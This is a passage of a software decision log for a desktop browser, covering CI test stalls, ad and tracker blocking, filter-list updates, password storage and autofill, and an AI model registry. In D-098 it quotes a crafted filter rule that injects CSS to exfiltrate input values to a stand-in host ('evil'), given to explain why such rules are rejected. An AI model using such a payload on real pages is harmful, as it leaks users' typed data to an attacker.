  rewriting the file: the store's fingerprint relies on the change time, which Windows
  stamps from a clock with ~16 ms ticks.

**Decision — host configuration (Linux runner, not the app):**

- Core dumps go to `|/bin/false`: the runner pipes them to `systemd-coredump`, and the
  tests that crash renderers on purpose waited 3.5 s and more for the dump (the crash
  panel did not appear within 5 s).
- Xvfb runs without a window manager, so a window never becomes maximized there (X11
  maximizing is a request to the window manager). `window-placement.spec.ts` checks a
  normal second window on Linux; restoring a maximized window is checked on macOS and
  Windows only.

**Still open (runner stalls):** after the fixes above, single different tests still
failed now and then: an import pacing slice of 258 ms on a slow macOS runner, and on Windows
runners a typed navigation to the loopback fixture server that got no response within 5 s
(three runs in a row, three different tests). Temporary logging showed the request gate
letting that request through within 1 ms and no response headers arriving before the app
quit; the cause (runner, fixture server or Chromium on Windows) was not found, and it is
kept open as a possible product bug (first loads on Windows), not only as a flake. What was
relaxed for them: the pacing test no longer holds a slice's **wall time** to 250 ms on CI
but main's **own CPU time** in each slice (`process.threadCpuUsage`, which a stalled
process does not accumulate), plus a new bound of a quarter of the whole import on every
platform; outside CI the 250 ms wall-time bound stays. e2e tests get one retry on CI
(D-090).

- Core dumps: the Linux runner piped them to `systemd-coredump`, which held each crashed
  renderer until the dump was read, and the crash panel took over 3.5 s. CI turns dumps
  off; an Ubuntu desktop that pipes dumps to a handler may show the same delay (noted in
  docs/phase-1-plan.md, "Known platform limitations").

**Rejected:** retries for the failures above that had a cause; `continue-on-error`;
skipping whole tests per platform; a window manager under Xvfb (one more moving part for a
single assertion).

---

### D-094 — The Docker e2e image stays out of CI (2026-12-01)

**Decision:** CI runs the e2e suite directly on the `ubuntu-24.04` runner under Xvfb
(D-091), not inside `docker/e2e.Dockerfile`. The image stays as written and unverified.

**Why:** getting it to run needs a seccomp profile derived from Docker's default for the
runner's Docker version (to be generated and pinned), and on an Ubuntu 24.04 host the
AppArmor user-namespace restriction also applies to container processes, so the sandbox
needs a profile for the container as well. That is several iterations of its own for a
second Linux run of the same suite. The runner job already covers Linux with the sandbox
on.

**Open:** verifying the image (and its seccomp profile) on a Docker host or in a separate
CI job.

---

### D-095 — Ad and tracker blocking: the Ghostery engine core, matched in the request gate (2026-12-01)

**Context:** D15 adds built-in ad and tracker blocking without extensions. Each tab
session already has exactly one `webRequest.onBeforeRequest` listener, the request gate
(D-060, D-078), and Electron allows only one per session.

**Decision:**

- **Engine:** `@ghostery/adblocker` 2.20.3 (`FiltersEngine`), the pure-JS core, pinned
  exactly and bundled into main like every library (D-036), not its Electron adapter
  (which installs its own `webRequest` listeners and injects scriptlets through a
  preload). License MPL-2.0; its dependencies are MPL-2.0 (`@remusao/*`,
  `@ghostery/url-parser`, `adblocker-content`, `adblocker-extended-selectors`) and MIT
  (`tldts-core`, `tldts-experimental`), all with license files. It does no network I/O of
  its own (its fetch helpers take an injected `fetch` and are never called). Chosen over
  writing a matcher (years of list-syntax edge cases) and over Brave's Rust engine (a
  native module per platform, against D-036's no-native-code bundle). Its notices are in
  `THIRD_PARTY_NOTICES.md`, with a note on where MPL source is available.
- **Prebuilt engine:** a Vite plugin (`scripts/vite/filter-engine.ts`) parses the bundled
  lists at build time (after checking their sha256 against `lists.json`) and emits
  `out/main/adblock/engine.bin`: a small container (`DNMFLTR1`, metadata JSON with the
  list versions and the engine format version, then the serialized engine, whose own
  checksum is verified on load). At startup main reads it and the profile's downloaded
  copy, deserializes only the one with newer lists (falling back to the other).
  Deserializing runs **on main and blocks it**: about 6 ms in Node and 76 ms in the app
  for 5.3 MB, once at startup (while the first window loads; subresource requests that
  arrive before it ends wait) and again after each list update, plus about 60 ms to
  re-check a downloaded engine's rules (D-098). Parsing lists never happens on main
  (updates parse in a utility process, D-096).
- **Where it matches:** in the request gate's single `onBeforeRequest`, after the
  `dainamo:` check and before the local network gate, so a blocked request costs no host
  lookup and never prompts. About 2 µs per request (Node, 50,000 requests). Requests that
  arrive before the first load ends wait for it; top-level navigations never wait.
- **Never blocked**, before the lists are asked: top-level navigations (`mainFrame`: a
  page on a listed host still opens); requests without an initiator (typed addresses,
  bookmarks, favicons, list updates); a download the user asked a tab for from its
  context menu (Save Image: Electron gives that request the page's origin and the type
  `other`, so a request of type `other` for a URL the tab's download budget holds an
  unexpired user grant for, D-028, is let through); `dainamo:` pages and
  anything they load, and the PDF viewer's `chrome-extension:` requests; anything in a
  tab showing a `dainamo:` page; non-web URLs. The browser UI, the import sandbox, the
  list download partition and internal pages are other sessions without the gate.
  Subframes and every subresource are matched. A `$redirect` rule counts as a block (no
  replacement resources are shipped).
- **Fails open:** a matcher error (logged once), or a blocker that throws (logged), blocks
  nothing: the request goes on to the local network gate, which still runs and still
  fails closed. Ad blocking is not a security boundary.

**Not done:** per-request `$csp`, `$removeparam` and HTML filtering (`loadCSPFilters` and
`enableHtmlFiltering` are off); no first-party detection beyond the engine's own
(`tldts` public suffixes).

### D-096 — EasyList and EasyPrivacy bundled; optional daily updates (2026-12-01)

**Context:** blocking must work offline and without a backend (local-first). Lists go
stale within weeks.

**Decision:**

- **Bundled:** `resources/filter-lists/easylist.txt` and `easyprivacy.txt` with
  `lists.json` (version, rule count, sha256, fetch time), refreshed in the repository with
  `npm run lists:update` (`scripts/update-filter-lists.ts`, same checks as the app). The
  lists are dual licensed GPLv3 / CC BY-SA 3.0; Dainamo uses them under **CC BY-SA 3.0**,
  attributed to "The EasyList authors (https://easylist.to/)" in
  `THIRD_PARTY_NOTICES.md` and Settings. The serialized engine is an adaptation of the
  lists under the same license.
- **Updates** (Settings → Privacy, `adblock.updateLists`, **off by default**): at most one
  check a day whatever its outcome (the time is stored before downloading), the first one
  a minute after startup or 3 s after the switch is turned on. Each list is one GET to its
  canonical https URL (`https://easylist.to/easylist/{easylist,easyprivacy}.txt`) through
  `session.fetch` of an in-memory partition used for nothing else
  (`dainamo-filter-lists`): no cookies or credentials (`credentials: 'omit'`), no cache,
  redirects refused. What leaves the machine is what any HTTP client sends: the IP
  address, a User-Agent and the request for the two files.
- **Bounds:** 8 MB per list (declared length, then what arrives), 60 s timeout, fatal
  UTF-8 decoding, then `checkList`: the `[Adblock Plus]` marker, the expected `! Title:`,
  a sane `! Version:`, 1,000 to 500,000 rules. Lists with the versions already in use are
  not parsed again.
- **Parse off main:** a `utilityProcess` (`?modulePath`, its own import-free bundle,
  build- and package-checked, forked with an empty environment) parses the lists and
  returns the serialized engine (60 s timeout, killed after answering, and killed when
  updates are turned off or the app quits). Main deserializes it, re-checks every rule
  (D-098), writes it to `<userData>/adblock/engine.bin` with a temp file and rename, then
  switches to it. Any failure keeps the current engine and logs a warning. A check
  cancelled that way is not recorded as failed. The last check's time and outcome are read
  at startup whatever the setting, so Settings shows them with updates off.
- **Trust model:** the lists are trusted as far as their canonical source is: an https
  GET to easylist.to (TLS-authenticated; no signature exists to check), plus the format
  bounds above. The parser is memory-safe JavaScript (the Ghostery core) in a utility
  process, which is **not an OS sandbox**: as D-087 recorded, a Node-enabled utility
  process keeps the user's file access. D-087 moved import parsing (arbitrary user files,
  hand-written parsers) into a sandboxed renderer; list parsing stays in the utility
  process because its input is two text files from one authenticated source, the engine
  needs no DOM, and the process gets no environment, no IPC beyond its one message port
  and no file paths. What it returns is untrusted: main deserializes it itself (the
  checksum inside the engine is computed by that process and proves only that the bytes
  arrived intact) and accepts it only if every rule passes the checks the parser applies
  (`engineIsSafe`). Deserialization is Ghostery's own code on main; a crafted engine that
  exploits it would need a bug in that JavaScript, not in native code.
- **Private windows** send no update requests of their own: there is one updater for the
  app, and private sessions use the same engine.

### D-097 — Site exceptions by host name; private windows keep theirs in memory (2026-12-01)

**Decision:**

- "Allow ads on this site" adds the tab page's **host name** (lowercase, without port or
  trailing dot) to `adblock_exceptions` (**migration 011**: `site` primary key,
  `added_at`; at most 5,000, oldest pruned). Host, not origin or registrable domain: it is
  what the panel shows, it covers http and https, and `www.` and other subdomains are
  separate decisions, like the per-site mute (D-067) but without its scheme.
- An exception applies to every request of a tab whose page is on that host (the tab's
  page decides, not the frame that asked; for a request without a tab, its initiator),
  and turns element hiding off there. The tab reloads after the switch.
- Exceptions are kept in memory and checked on every request; the profile's list is
  written after. Private windows read the profile's exceptions and keep their own changes
  in memory only, forgotten with the private session, like D-067's muted sites. A private
  tab or request with no private session's exceptions (it should not happen) fails
  closed: nothing is allowed and changes are refused, never the profile's list.
- IPC: the browser UI names a tab of its own window; main reads the site from the tab, so
  a renderer can never name a site. Settings lists and removes the profile's exceptions
  (`isAdblockSite` validated, at most 255 characters).

### D-098 — Element hiding with CSS only; no scriptlets (2026-12-01)

**Decision:**

- On `dom-ready` main inserts the page's hostname rules and the lists' unkeyed generic
  rules with `webContents.insertCSS(css, { cssOrigin: 'user' })`, main frame only.
- On `dom-ready` and `did-finish-load`, a read-only script in isolated world 1095 collects
  at most 2,000 class names, ids and link targets (of at most 20,000 elements); main
  validates the answer and inserts the generic rules keyed by them. Nothing is written to
  the page and no page script sees the collector.
- **Never run:** scriptlets (`+js(...)`) and any other list-supplied JavaScript
  (`getInjectionRules: false`), extended (procedural) selectors (`loadExtendedSelectors`
  off), HTML filtering and `$csp` rules. A list update can therefore change what is
  hidden and blocked, but cannot run code in pages.
- **No list-supplied CSS:** Ghostery copies a rule's text into CSS as written, and its
  CSS validation does nothing without a DOM, so a rule such as
  `body:style(color:red } input[value^="a"]{background:url(https://evil/a)} x{y:z)` or the
  selector `a{} input[value^=b]{background:url(…)} b` would inject arbitrary CSS
  (attribute-selector exfiltration, restyling). So `:style()` rules (custom styles) are
  dropped, and a selector is kept only if it has no `{`, `}`, `;`, `@`, `<`, `/` (outside
  quotes), backslash, control character or `-->`, has balanced `()`, `[]` and quotes, and
  is at most 2,048 characters (`isSafeSelector`). Main builds the CSS itself from those
  selectors, 1,024 per rule, each rule ending in `{ display: none !important; }`, and
  checks every selector again there. Of the bundled lists' 24,632 cosmetic rules, 223 are
  dropped (4 custom styles; most others are backslash-escaped selectors).
- **Bounded regular expressions:** list `/…/` network rules run on main for every request,
  so a regex with catastrophic backtracking could stall it. A regex is kept only if it is
  at most 256 characters, has no backreference (`\1`, `\k<…>`) and no quantified group
  whose content repeats or alternates (`(a+)+`, `(a|aa)*`, `(a?){20}`), and at most 1,000
  are kept (`isSafeRegexSource`; the bundled lists have 26, none dropped).
- **Where it is checked:** the same rules (`buildEngine`, `engine-file.ts`) at build time,
  in the parser process, by main for every downloaded engine (`engineIsSafe`, about 60 ms,
  before it is stored) and by `verify-build.ts` for the bundled engine.
- Not done: subframes get no element hiding, and content added after the load is hidden
  only by the rules already inserted.

### D-099 — The shield: per-tab counts, a bar for its panel, e2e overrides (2026-12-01)

**Decision:**

- **Count:** requests blocked per tab webContents, sent to the browser UI at most every
  150 ms (`adblock:tab-state-changed`). It follows the committed page: from a tab's
  top-level response that is not a redirect (`onHeadersReceived`, before the commit), blocks
  are kept apart; on `did-navigate` they become the new page's count, and if loading stops
  without a commit (a download, a 204, an error) they go back to the page still shown.
  So blocks from the old page's unload and the new page's first requests are both
  counted for the right page. Same-document navigations do not reset it.
- **Shield:** a toolbar button after the address bar on web pages only (status `on`,
  `allowed`, `off`), with the count as a badge. Its panel is a bar between the toolbar and
  the page (native views paint over DOM popovers, D-020) with the count, "Block on
  <site>" (off = "Allow ads on this site") and a link to Settings → Privacy. It closes on
  Escape, its close button, a tab switch or a navigation.
- **Settings → Privacy → Ads and trackers:** the master switch (`adblock.enabled`,
  default on), the update switch with the lists and versions in use and the last check,
  and the sites where ads are allowed, each removable.
- **e2e overrides** (unpackaged builds only, like `DAINAMO_E2E_PUBLIC_ORIGINS`):
  `DAINAMO_E2E_FILTER_RULES` (at most 16 KB of rules the engine is built from instead of
  the bundled one; updates are off then) and `DAINAMO_E2E_FILTER_LIST_URLS` (both lists'
  update URLs on `http://127.0.0.1:<port>/`; lists need only 10 rules then). The packaged
  smoke test sets both and checks that the bundled engine still loads.

### D-100 — Node.js 24.11+ for development, matching Electron 45's Node (2026-12-02)

**Context:** `engines` allowed Node 22.18+, but a one-off CI run on 22.18.0 failed 15 unit
tests (D-090): `node:sqlite` "column index out of range" in the history and shortcut
repositories, and a `windows-1252` bookmark file not decoded. Electron 45.5 itself runs
Node 24.22 (`process.versions.node` under `ELECTRON_RUN_AS_NODE`), so the app was never
affected; only the tools and unit tests, which run on the developer's Node, were.

**Decision:** raise the floor to Node 24.11 (the first LTS release of the 24 line) in
`engines`, README, AGENTS.md and development.md, instead of making the tests pass on
Node 22.

**Why:** unit tests then run on the same Node major as the app's main process, so
`node:sqlite` and `TextDecoder` behave as in production. Supporting Node 22 would mean
working around differences the shipped app never meets. CI already uses Node 24
(`.nvmrc`), as does the Docker e2e image.

**Not verified:** no run on exactly 24.11.0; CI uses the newest 24.x.

### D-101 — Runner disk stalls surfaced at the cookie database open; Windows opens it at startup (2026-12-02)

**Context:** D14 left an open bug (D-093, "Still open"): on Windows runners a test's first
typed navigation to the loopback fixture server sometimes got no response within 5 s, after
the request gate had let it through. D16 looked at it with Chromium's net-log
(`--log-net-log`, one per launch, temporary diagnostic workflow on `windows-2025`).

**What the net-logs show:** Chromium opens a persistent session's cookie database (on a new
profile: creates it) on the first cookie access, and every request that may carry cookies
waits for it before it is sent (`URL_REQUEST_START_JOB` → `COOKIE_PERSISTENT_STORE_LOAD`,
and only then `NETWORK_DELEGATE_BEFORE_START_TRANSACTION`). The first such access was the
first page load's main request. On Windows runners the open took 152–641 ms (p50 254 ms,
200 launches on new profiles) against about 2 ms on a macOS arm64 machine; it was the
first request's only noticeable wait. In the two stalls caught with a net-log (a CI-like
run without retries, `print.spec.ts` 98 and `permissions.spec.ts` 396) the whole runner's
I/O had stalled: in the same launch the app's own filter engine load took 4.3 s instead of
the usual 0.5–1.5 s and the UI came up late. The first request happened to be waiting in
`COOKIE_PERSISTENT_STORE_LOAD`, which had not finished 4.9 s and 8.1 s later, and the
fixture server never saw a connection. Two processes making synced 64 KB writes reproduced
it: 2 of 120 first loads took over 3 s, with cookie loads of 3.9 and 5.7 s. So the failures
came from runner disk stalls; the cookie database open is where the first request was
waiting when they happened, not a fault of its own.

**Ruled out (observed):**

- **Proxy resolution:** the runners' system settings have WPAD auto-detect on, so each
  session runs Chromium's PAC decider (DHCP, then nothing found), but it finished before the
  first request in every net-log, and the request's proxy step took 1–4 ms. Launches with
  `--no-proxy-server` (no PAC decider at all) waited for the cookie database the same way,
  and `local-network-addresses.spec.ts`, which passes it, stalled in D14.
- **The request gate:** the request was past `NETWORK_DELEGATE_BEFORE_URL_REQUEST` (Electron's
  `webRequest` hooks) in the network service; D14's logging showed both callbacks answered.
- **The fixture server:** listening (on `127.0.0.1`, before the launch) and never connected
  to in the stalls. Host resolution: an IP literal. Windows Defender real-time protection is
  off on the runners.

**Inferred, never measured on a desktop:** real first loads on Windows wait for the same
database open, for as long as the disk takes: on a healthy disk the few hundred ms above,
and nothing seen suggests a hang. No Windows desktop, hard disk or large cookie database was
measured.

**Decision:**

- **On Windows**, `setupBrowsingSession()` starts opening the regular session's cookie
  database when the session is set up (`warmCookieStore()`,
  `src/main/app/cookie-store-warm-up.ts`): a cookie lookup for
  `https://cookie-store-warm-up.invalid/`, which returns nothing. It logs
  `cookie database opening`, then `cookie database opened` with its duration (scope
  `browsing-session`). The lookup resolves once the database is opened and initialised and
  that URL's key is loaded; Chromium may still be loading the other cookies after that. A
  store that cannot answer is logged as a warning and left to the first page load. Private
  sessions keep cookies in memory and are not touched.
- **Windows only**, because the latency was measured there and because there the cookie
  key in packaged builds (the `EnableCookieEncryption` fuse) is protected with DPAPI, which
  never prompts. On macOS the key is in the Keychain and on Linux in the desktop's secret
  store: opening the database at startup could newly ask for Keychain access or a keyring
  unlock at every launch, including launches that only show `dainamo://newtab`. Nothing has
  checked that (the packaged smoke test runs with `--use-mock-keychain`, and Linux CI has no
  secret store), so macOS and Linux open it on first use, as before; the open took about
  2 ms on macOS arm64. **Open:** whether a startup warm-up would prompt there.

**Effect (Windows runners, net-log):** a small latency gain. The load starts about 200 ms
before a navigation sent as soon as the UI is up, so such a navigation's wait for the
database fell from p50 254 ms (max 641) to p50 187 ms (max 557); a navigation sent later
than the load (400 ms p50 there) does not wait at all. It does not fix the test failures: a
stalled disk stalls the warm-up as well. What keeps the e2e tests stable is the harness
waiting for the open (D-102). Other startup steps stay exposed to runner stalls, for
instance the browser UI's page load (D14's `private.spec.ts` 183 flake: a private window's
UI page did not load) and the filter engine load.

**Rejected:** leaving Windows lazy (every first load after launch pays the open, a few
hundred ms on runners); a warm-up on every platform (possible Keychain or keyring prompts,
unverified); a global `--no-proxy-server` or explicit proxy settings (not the cause, and
users' proxy settings must apply); in-memory cookies (cookies must persist).

### D-102 — e2e launches on Windows wait for the app to open the cookie database; net-logs on demand (2026-12-02)

**Decision:**

- **On Windows**, `launchApp()` returns once the app has logged `cookie database opened`
  (D-101), read from the profile's `main.log`. The harness does no cookie lookup of its own,
  so the app alone opens the store, in the product's order. This wait is what keeps the
  Windows e2e tests stable on stalled runners: a test's navigation wait is about what the
  navigation does, a new profile's database setup is the launch's, and on a stalled runner
  the launch now takes longer instead of a navigation missing its 5 s wait.
- **Not a raised timeout** (the D16 brief excluded those): the launch waits for a concrete
  readiness condition the app reports; no navigation, poll or test timeout was raised. The
  wait is bounded at 20 s, inside the 30 s test timeout: past it the launch fails with "the
  app did not open the cookie database within 20000 ms", and the app's warning (store could
  not answer) fails it at once.
- **A failed launch** closes the app (bounded at 10 s, then `killApp()`), attaches its
  `main.log` and net-log, and removes a profile it created. Problems in those steps go to
  stderr and never replace the launch's own error.
- **macOS and Linux: no wait.** The app does not warm up there (D-101), and the open takes
  about 2 ms on first use. The first D16 version did its own cookie lookup in the harness,
  which opened `persist:browsing` before the app's session setup, an order the product never
  uses; it was dropped rather than moved after `browser UI loaded`.
- `launchApp({ waitForCookieStore: false })` skips the wait, for tests of startup itself.
- **`first-load.spec.ts`** (Windows only; skipped elsewhere with the reason): without the
  harness wait, the app logs `cookie database opening` before `browser UI loaded` (catches a
  missing or late warm-up) and then `cookie database opened`, and in Chromium's net-log the
  database's one load began and ended before the first page request existed. Mutation
  checks, run on macOS with the Windows-only paths temporarily enabled there: with the
  warm-up call removed the test fails (no `cookie database opened` within 20 s), and so does
  every harness launch; with the warm-up delayed by 3 s it fails at the log order. A first
  version compared only when the load and the request began; on a Windows runner both began
  in the same millisecond once, so the test waits for the log line first.
  `tests/e2e/support/net-log.ts` reads a net-log, also an unfinished one.
- `DAINAMO_E2E_NET_LOG=1` makes every launch write a net-log into the test's output folder,
  kept and attached for failed tests only (as `main.log`), so a network stall can be read
  from CI's `e2e-results-<OS>` artifact. A test that passes its own `--log-net-log` keeps
  it (one switch per launch). Off by default: CI does not set it.

**Rejected:** longer navigation waits or more retries (would hide a stall instead of
removing it from what the test measures); a cookie lookup in the harness (opened the store
in an order the product never uses); a test-only "ready" signal (the log lines are the
app's ordinary diagnostics, as `browser UI loaded` is for the packaged smoke test).

### D-104 — Saved logins encrypted one by one with safeStorage; refused without a keyring (2026-12-02)

**Context:** D17 stores site passwords. Electron's `safeStorage` encrypts with the OS
keychain (macOS Keychain, Windows DPAPI, Linux Secret Service or KWallet). On Linux,
Chromium's async encryptor (`os_crypt_async`, as built into Electron 45) tries the key
providers in order and uses the last one that gives a key: the XDG portal (tag `v12`, behind
a feature flag), the Secret Service or KWallet (`v11`), then `PosixKeyProvider` (`v10`), a
fixed key derived from the public password "peanuts". Without a keyring it falls back to `v10`
and still reports encryption as available: encryption anyone can undo.
`getSelectedStorageBackend()` names the sync backend Chromium picked from the desktop and
`--password-store`: `basic_text` (desktop not recognised, or `--password-store=basic`),
`gnome_libsecret`, `kwallet*`, or `unknown` before the app is ready. It does not say whether
a keyring answered.

**Decision:** migration 012 adds `logins` (origin in plain text, user name and password as
separate `safeStorage` blobs, created/updated/last-used times, times used) and
`logins_never_saved`. Each value is encrypted on its own with the async API
(`encryptStringAsync`), so nothing blocks the main process. On Linux, the first time logins
are read or saved, the app sets the encryptor up (`isAsyncEncryptionAvailable`), encrypts a
probe value and reads its tag: only `v11` or `v12`, with a `gnome_libsecret` or `kwallet*`
backend read after that set-up, count. Anything else (`v10`, an unknown tag, `basic_text`,
`unknown`) makes the password manager unavailable: the offer bar and the passwords page say
so ("no system keyring") and nothing is written. A user of a desktop Chromium does not
recognise (e.g. a tiling window manager with GNOME Keyring running) passes
`--password-store=gnome-libsecret`, as for Chrome. The check and its outcome (backend, tag)
are logged. The packaged smoke test runs it on Linux CI both ways: with no keyring,
`--password-store=gnome-libsecret` still gets `v10` and is refused; under
`dbus-run-session` with an unlocked GNOME Keyring it gets `v11` and is allowed (a gated
startup switch, `--dainamo-check-login-encryption` with
`DAINAMO_SMOKE_LOGIN_ENCRYPTION_CHECK=1`, like D-071's import check). KWallet and the portal
are not tested.

Origins stay readable so the address bar's key needs no decryption (an in-memory set).
Passwords never enter settings, the session file, logs, crash reports or history. Main never
sends a password to the browser UI; dainamo://passwords gets one only on "Show" after
re-authentication (D-107). Deleting a login or replacing its user name or password runs with
SQLite's `secure_delete` on (only around those writes), then checkpoints and truncates the
write-ahead log, so the old rows are not left in the database file's free space or in the
log. Copies outside SQLite (filesystem snapshots, backups, an SSD's remapped blocks) are out
of reach.

**Why:** the OS keychain is the only key store a local-first app has. Storing logins under a
public key would look encrypted without being so, and only the ciphertext's tag tells which
key the encryptor really used. Encrypting user names too keeps account names out of a copied
profile. The cost is one decryption per user name when listing, which is bounded (10,000
logins), and a few extra writes per deleted or changed login.

### D-105 — Login capture in a fixed isolated world, offered after the page shows success (2026-12-02)

**Context:** to offer saving a login, main must see what the user typed into a page,
without trusting the page and without code the page can influence.

**Decision:** a fixed script runs in isolated world 1104 (D-082 uses 1081, D-098 1095) of
regular windows' tabs, on pages whose origin is not opaque (D-106). It listens only to
trusted (`isTrusted`) input, change, submit, Enter and click events in the main frame and its
same-origin frames (cross-origin frames have no readable document), and remembers the last
login per document. Main reads the page only at these moments, all started by the user or by
the page's own navigation:

- when the user presses the mouse or Enter in the page (before the press is handled: a fast
  server can replace the page before a later read is answered);
- 60 and 400 ms after a click or Enter (submit handlers have run);
- 300 ms after the user stops typing in the page;
- when the page starts a main-frame navigation (a form submit, a script): the old document
  answers if it still can. Navigations the browser starts (typed address, reload, back or
  forward from the browser UI, which Electron reports with no initiating frame) read
  nothing and drop what was read before;
- 1.2, 2.5 and 5 seconds after a click or Enter without navigation (a single-page app: the
  password field is gone);
- once the next page of a sign-in has loaded (below).

What is read is the submitted login, or else the form of the password field the user last
typed into; the latter stands for the login for 10 seconds (Electron runs page scripts only
once a loading page has committed, so a read at navigation start may be answered by the new
page). A submitted login waits 30 seconds for its page to commit. Timers forget both. The
page's answer must match the committed origin, or it is dropped.

A login is offered only after the next commit with a status under 400, and, when that page
is on the login's origin, only once it has loaded (or after 10 seconds) without showing a
password field: many sites answer a wrong password with 200 and the sign-in form again, and
offering then would replace a good saved password ("Update"). A sign-in whose next page has
a password field for another reason (a "change password" box) is not offered. A single-page
app's login is offered when its password field disappears. The offer is Save / Update /
Never for this site / Not now, in a bar drawn by the browser UI, with the activation delay of
other prompts. Never in private windows (and a private window's fill or sign-in counts no
use either: it writes nothing to the profile, D-051); never for sites the user said "Never"
to; nothing if `passwords.offerToSave` is off. Plain-http sites (not loopback) are offered
with a "Not secure" warning, as Chrome does. An HTTP sign-in prompt's typed answer (D-046)
is offered once its page loads without another 401.

**Why:** reading only at user-driven moments keeps the page from triggering reads; waiting
for a successful commit and a page without the form avoids saving mistyped passwords.
Heuristics live in one pure function (`chooseLogin`) that is unit tested.

### D-106 — Filling only on the user's action, for exactly the page's origin (2026-12-02)

**Context:** autofill on page load lets any injected script on a page harvest the
password, and loose matching (subdomains, http/https) widens that to other sites.

**Decision:** nothing is filled until the user clicks the key in the address bar (shown only
when logins exist for exactly the origin of the committed page: scheme, host and port) and
picks an account. Main checks the login's origin against the tab's committed origin, which
requires the main frame's origin (`mainFrame.origin`) to equal its URL's: a document served
with `Content-Security-Policy: sandbox` (or otherwise opaque) has the site's URL but not its
origin, so its script is not the site's, and it gets no key, no fill and no capture. Then a
fixed script, with the values embedded as JSON data, checks the origin of every document it
touches as that document's own script sees it (`window.origin`, refusing `"null"`; not
`location.origin`, which is the URL's) and fills the focused login form (followed into
same-origin frames only) or the first visible password field of the page or its same-origin
frames. `document.domain` changes neither. No public-suffix or subdomain matching, no https
login on the http page of the same host or the reverse, never into cross-origin or opaque
frames. If the page navigated between main's check and the fill, the script runs in the new
document and refuses it. The password never passes through the browser UI renderer. Private
windows may fill. The HTTP sign-in prompt prefills the saved user name; the user still clicks
Sign in, and main supplies the password.

**Why:** a fill gesture per use is the strongest protection against password harvesting,
and exact origins avoid phishing lookalikes and shared hosting. Subdomain matching is
deliberately left out (MISSING_FEATURES.md).

### D-107 — dainamo://passwords, re-authentication and the clipboard (2026-12-02)

**Decision:** a new internal page (`passwords`, its own IPC surface; Settings only toggles
`passwords.offerToSave` and links to it) lists, searches, edits and deletes logins, shows the
"Never saved" sites, and reveals, copies and exports passwords. Reveal, copy and export ask
the OS to re-authenticate first, valid for 60 seconds per page: Touch ID on macOS
(`systemPreferences.promptTouchID`). Once Touch ID has been offered in a run (a page was told
"Touch ID", or it prompted), it becoming unavailable (a closed lid, a keyboard unplugged)
refuses these requests instead of letting them through, until it is back or the app
restarts. Electron has no API for the macOS login password, Windows Hello or a Linux prompt,
so on Windows, Linux and Macs without Touch ID it asks nothing, and the page says so instead
of pretending; there, an export must also be confirmed by typing "export" in the page.
Copying happens in main: one `clipboard.write()` puts the text and the OS's "do not record"
marker on the clipboard together (macOS `org.nspasteboard.ConcealedType`, checked on macOS
26; Windows `ExcludeClipboardContentFromMonitorProcessing`, which keeps it out of clipboard
history and cloud sync; Linux `x-kde-passwordManagerHint`, which KDE's Klipper honours;
other Linux clipboard managers have no common marker). If the OS refuses the marker, the
text is copied without it (logged). Main remembers only a SHA-256 of the password and clears
the clipboard after 30 seconds (and at quit) only if it still holds that password.

**Why:** re-authentication keeps someone at an unlocked computer from reading passwords on
Macs that can do it, and must not silently stop; a typed confirmation is the most a page can
ask where the OS offers nothing, and it stops a stray click from writing every password to a
file. Being explicit is better than a fake prompt.

### D-108 — CSV import and export; no direct import from other browsers' stores (2026-12-02)

**Decision:** export writes Chrome's format (`name,url,username,password,note`) atomically,
after a plain-text warning and re-authentication (D-107). The save dialog opens in Downloads,
not Documents, which is often synced to a cloud. The file is created with mode 0600 (owner
only) on macOS and Linux; Windows ignores the mode, and the file gets the folder's ACL (for
Downloads, the user's own). Values are written as they are: a field starting with `=`, `+`,
`-` or `@` is not prefixed, as Chrome does not, so the file imports into other password
managers unchanged; a spreadsheet app opening it may run such a field as a formula. The
warning says to open it only to import it. Import reads Chrome, Firefox and Safari CSV
exports with a strict RFC 4180 parser: at most 4 MB, 10,000 rows, 64 columns, 16 KB per
field; rows that are not http(s) origins, have credentials in the URL, no password, oversized
values or NUL characters are counted as invalid. Logins already saved keep their password
(counted as conflicts). Direct import from other browsers' password stores is left out:
Chrome's and Edge's are encrypted with keys in the OS keychain under their own names (asking
for them would show a keychain prompt naming another app), and Firefox's need NSS and the
user's primary password.

**Why:** CSV is what every browser exports, and the parser stays small and auditable.
Prefixing formula-like fields would protect a spreadsheet user but corrupt passwords that
start with those characters when the file is imported elsewhere.

### D-109 — e2e substitutes for safeStorage and re-authentication, unpackaged only (2026-12-02)

**Decision:** like D-060's `DAINAMO_E2E_PUBLIC_ORIGINS`, `DAINAMO_E2E_FAKE_SAFE_STORAGE=1`
replaces the OS encryption with a marked, reversible encoding and
`DAINAMO_E2E_REAUTH=allow|deny|none` answers re-authentication (`none`: a machine without
any, as on Windows and Linux), only when `app.isPackaged` is false. The packaged smoke test sets both and checks the log line
`password manager ready` reports `encryption: "os"` and a re-authentication other than
`test`.

**Why:** CI machines have no unlocked keychain (macOS prompts, Linux has none), and tests
must not touch the developer's keychain. Packaged builds can never use either. The Linux
keyring check (D-104) is the one place the real encryption runs in CI.

### D-110 — The ModelRegistry: one adapter per provider, the user's default or none (2026-12-02)

**Decision:** `src/main/ai/model-registry.ts` implements the plan's `ModelRegistry` with the
plan's names and semantics unchanged (`model-registry-types.ts`): `providers()` and
`provider(id)` return only enabled providers; `defaultModel()` is the model the user chose
as default, or null when there is none or its provider is disabled, removed or has no model.
It never falls back to another provider's model: disabling a local default must not quietly
send the next conversation to a remote one. Exactly one model is the default: choosing one
clears every other provider's choice in the same transaction, and
`ai:set-default-model { selection: null }` clears it. `onChange` fires after any change to
providers, keys or the default. Main's service adds `adapterOf(id)` (any provider, for
Settings' "Test connection" of a disabled one), `configOf(id)` and `dispose()`. A new default
keeps the adapter; a rename rebuilds it (its name is in its messages). Each adapter gets a
lifetime `AbortSignal` and a memory of what it learned (model limits, capabilities), both
owned by the registry and renewed (the old signal aborted) only when the provider is removed,
disabled, re-pointed or its key changes, so requests in flight stop at once and end with an
`unavailable` "removed or changed" error; a rename keeps them running and keeps the memory.
`location` is `local` only for this device (loopback); a provider on the local network
counts as `remote`, and Settings shows the finer `network` (this device, local network,
remote). The browser UI gets a read-only channel, `ai:list-available-models`, listing the
enabled providers' models (provider id and name, model id and name, local/remote; no keys,
no addresses), for P2-2's picker. It contacts the providers, so it is bounded in main:
calls made while one runs share its answer, each provider's answer (including one from
"Test connection") is reused for 60 s while its address, key and enabled state are unchanged
unless the caller passes `refresh: true`, and each provider gets 10 s (`Promise.allSettled`),
so one hung provider is reported unavailable without holding up the rest. Its change event,
`ai:models-changed`, fires only when the enabled providers' connections or the default
change (not on a rename), and listeners must not re-list in response, only when the user
opens the picker. No other surface reaches the registry.

